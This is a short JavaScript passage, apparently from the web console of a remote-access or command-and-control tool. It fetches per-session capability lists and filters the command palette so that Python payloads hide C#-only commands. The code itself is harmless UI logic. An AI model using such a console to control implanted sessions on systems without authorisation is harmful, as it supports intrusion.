  // 用 v2 的 can 清单校准命令面板/快捷条（Python 载荷不再显示只属于 C# 的命令）
  api("/api/v2/sessions").then(v2 => {
    const byId = {};
    (v2.sessions || []).forEach(x => { if (x.id && Array.isArray(x.can)) byId[x.id] = x.can; });
    S.sessions.forEach(s => { if (byId[s.id]) s.can = byId[s.id]; });
    if (typeof syncCmdTrack === "function") syncCmdTrack();
  }).catch(() => {});
}
